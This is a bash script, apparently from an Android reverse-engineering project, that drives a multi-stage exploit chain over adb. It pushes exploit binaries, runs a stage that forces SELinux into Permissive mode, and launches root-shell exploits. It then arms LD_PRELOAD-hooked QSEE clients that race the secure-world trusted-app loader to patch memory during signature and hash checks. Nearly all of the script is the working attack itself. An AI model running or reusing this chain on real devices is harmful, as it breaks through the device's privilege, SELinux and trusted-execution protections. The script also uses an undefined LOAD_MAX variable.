#!/bin/bash
# Two serialized loader experiments in one root window (one boot).
# Both clients are pre-started (exec from /data works before the capable
# stage), wait on separate marker files, and run in sequence after capA wins.
cd /home/dev/deeps/keyone-re || exit 1
APATH=${APATH:-/firmware/image}
UPTIME_MIN=${UPTIME_MIN:-120}
GATE_MAX=${GATE_MAX:-100}
STAGE2=${STAGE2:-330}
RACE_DUMP=${RACE_DUMP:-0}
A_SEQ=${A_SEQ:-isdbtmm+,isdbtmm}
A_PLAN=${A_PLAN:-01}
A_MODE=${A_MODE:-hammer}
A_OFF=${A_OFF:-0x3000}
A_LEN=${A_LEN:-0x100}
A_PATCH=${A_PATCH:-0}
A_TRIES=${A_TRIES:-4}
A_HOG=${A_HOG:-256}
B_SEQ=${B_SEQ:-isdbtmm+,isdbtmm}
B_PLAN=${B_PLAN:-01}
B_MODE=${B_MODE:-toggle}
B_OFF=${B_OFF:-0x3000}
B_LEN=${B_LEN:-0x8}
B_PATCH=${B_PATCH:-0}
B_TRIES=${B_TRIES:-8}
B_HOG=${B_HOG:-0}
echo "=== race_multi start $(date) A=$A_MODE/$A_OFF+$A_LEN plan=$A_PLAN B=$B_MODE/$B_OFF+$B_LEN patch=$B_PATCH ==="
timeout 120 adb wait-for-device || { echo NO_DEVICE; exit 2; }
adb push tools/qsee_client /data/local/tmp/qsee3 >/dev/null || echo PUSH_QSEE_FAIL
adb push tools/libloadrace.so /data/local/tmp/libloadrace.so >/dev/null || echo PUSH_RACE_FAIL
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_MEM_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh >/dev/null || echo PUSH_ROOTSH_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh2 /data/local/tmp/ghostlock-rootsh2 >/dev/null || echo PUSH_ROOTSH2_FAIL
adb push exploits/root-key1/bin/ghostlock-selinux /data/local/tmp/ghostlock-selinux >/dev/null || echo PUSH_SELINUX_FAIL
adb shell 'chmod 755 /data/local/tmp/qsee3 /data/local/tmp/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh2 /data/local/tmp/ghostlock-selinux; chmod 644 /data/local/tmp/libloadrace.so /data/local/tmp/wait_mem.sh'
timeout 120 adb shell 'i=0; while [ $i -lt 110 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done; getprop sys.boot_completed'
adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/clientA.log /data/local/tmp/clientB.log /data/local/tmp/raceA.log /data/local/tmp/raceB.log /data/local/tmp/client_diag_*.txt /data/local/tmp/goA /data/local/tmp/goB /data/local/tmp/selinux.log; rm -f /data/local/tmp/client_pid; sync'
echo "--- settle (uptime >= ${UPTIME_MIN}s) ---"
timeout 300 adb shell "i=0; while [ \$i -lt 300 ]; do u=\$(cut -d. -f1 /proc/uptime); [ \$u -ge $UPTIME_MIN ] && break; sleep 1; i=\$((i+1)); done; cat /proc/uptime"
echo "--- load settle (< ${LOAD_MAX}) ---"
timeout 400 adb shell "i=0; while [ \$i -lt 200 ]; do l=\$(cut -d' ' -f1 /proc/loadavg); li=\${l%.*}; [ \$li -lt $LOAD_MAX ] && break; sleep 2; i=\$((i+1)); done; cat /proc/loadavg"
echo "--- gate ---"
timeout 400 adb shell "sh /data/local/tmp/wait_mem.sh 45000 $GATE_MAX" 2>&1 | tail -3
echo "--- stage1 ---"
adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
timeout 95 adb shell 'i=0; while [ $i -lt 60 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done; getenforce' 2>&1 | tail -2
GE=$(timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r')
echo ">>>> GE=[$GE]"
[ "$GE" = "Permissive" ] || { echo NO_WIN; exit 3; }
echo "--- arm A and B ---"
adb shell "nohup env LD_PRELOAD=/data/local/tmp/libloadrace.so LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 RACE_LOG=/data/local/tmp/raceA.log RACE_DUMP=${RACE_DUMP:-0} RACE_PLAN='$A_PLAN' RACE_MODE=$A_MODE RACE_OFF=$A_OFF RACE_LEN=$A_LEN RACE_PATCH_WORD=$A_PATCH /data/local/tmp/qsee3 --wait-go --go-path /data/local/tmp/goA --ta-wait 0 --path $APATH --seq $A_SEQ --load-only --dmesg-after --tries $A_TRIES --hog-mb $A_HOG > /data/local/tmp/clientA.log 2>&1 &"
adb shell "nohup env LD_PRELOAD=/data/local/tmp/libloadrace.so LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 RACE_LOG=/data/local/tmp/raceB.log RACE_DUMP=0 RACE_PLAN='$B_PLAN' RACE_MODE=$B_MODE RACE_OFF=$B_OFF RACE_LEN=$B_LEN RACE_PATCH_WORD=$B_PATCH /data/local/tmp/qsee3 --wait-go --go-path /data/local/tmp/goB --ta-wait 0 --path $APATH --seq $B_SEQ --load-only --dmesg-after --tries $B_TRIES --hog-mb $B_HOG > /data/local/tmp/clientB.log 2>&1 &"
timeout 20 adb shell 'sleep 2; ps -A 2>/dev/null | grep -c qsee3; grep -h "waiting for" /data/local/tmp/clientA.log /data/local/tmp/clientB.log 2>/dev/null'
echo "--- stage2 (background rootsh, daemon recipe) ---"
S2_OK=0
for BIN in ghostlock-rootsh ghostlock-rootsh2; do
  adb shell "cd /data/local/tmp && rm -f rootshell_up root_go root_ok root_proof; nohup ./$BIN > /data/local/tmp/$BIN.log 2>&1 &" >/dev/null 2>&1
  echo ">> launched $BIN"
  DEVLOST=0
  for i in $(seq 1 75); do
    st=$(timeout 6 adb get-state 2>/dev/null | tr -d '\r')
    [ "$st" = "device" ] || { DEVLOST=1; break; }
    r=$(timeout 6 adb shell '[ -f /data/local/tmp/root_go ] && echo yes || echo no' 2>/dev/null | tr -d '\r')
    [ "$r" = "yes" ] && { S2_OK=1; break; }
    sleep 2
  done
  [ "$S2_OK" = 1 ] && break
  [ "$DEVLOST" = 1 ] && { echo ">> device lost during $BIN"; break; }
  echo ">> $BIN missed; in-boot retry with next variant"
done
if [ "$S2_OK" != 1 ]; then
  echo ">>>> STAGE2_FAILED"; echo "=== $(basename "$0") end $(date)"; exit 4
fi
echo ">>>> STAGE2_OK"
tail -4 /data/local/tmp/ghostlock-rootsh.log 2>/dev/null || true
echo "--- run A ---"
adb shell 'touch /data/local/tmp/goA' 2>/dev/null
A_DONE=0
for i in $(seq 1 150); do
  D=$(timeout 20 adb shell 'grep -c "client seq done" /data/local/tmp/clientA.log 2>/dev/null' 2>/dev/null | tr -d '\r')
  [ -n "$D" ] && [ "$D" -ge 1 ] && { A_DONE=1; break; }
  sleep 2
done
echo ">>>> A_DONE=$A_DONE"
echo "--- run B ---"
adb shell 'touch /data/local/tmp/goB' 2>/dev/null
B_DONE=0
for i in $(seq 1 150); do
  D=$(timeout 20 adb shell 'grep -c "client seq done" /data/local/tmp/clientB.log 2>/dev/null' 2>/dev/null | tr -d '\r')
  [ -n "$D" ] && [ "$D" -ge 1 ] && { B_DONE=1; break; }
  sleep 2
done
echo ">>>> B_DONE=$B_DONE"
timeout 60 adb shell 'echo "=== A"; tail -100 /data/local/tmp/clientA.log 2>/dev/null; echo "=== raceA"; tail -80 /data/local/tmp/raceA.log 2>/dev/null; echo "=== B"; tail -100 /data/local/tmp/clientB.log 2>/dev/null; echo "=== raceB"; tail -80 /data/local/tmp/raceB.log 2>/dev/null' 2>&1
timeout 60 adb shell 'echo "=== diag files"; ls -l /data/local/tmp/client_diag_*.txt /data/local/tmp/dmesg_*.txt 2>/dev/null; for f in /data/local/tmp/dmesg_*.txt; do echo "## $f"; grep -aiE "qseecom|scm|load app|load_app|securemm|isdbtmm|ssd|auth|hash|trust|verify|fail" "$f" 2>/dev/null | grep -avE "BIDE|logd:|lowmemorykiller|rpmb" | tail -50; done; for f in /data/local/tmp/client_diag_*.txt; do echo "## $f"; grep -aiE "tzdbg|mount debugfs|read .* bytes|qsee|ssd|auth|hash|load|verify|fault|exception" "$f" 2>/dev/null | grep -avE "BIDE|logd:|lowmemorykiller|rpmb" | tail -60; done' 2>&1
echo "=== race_multi end $(date) ==="
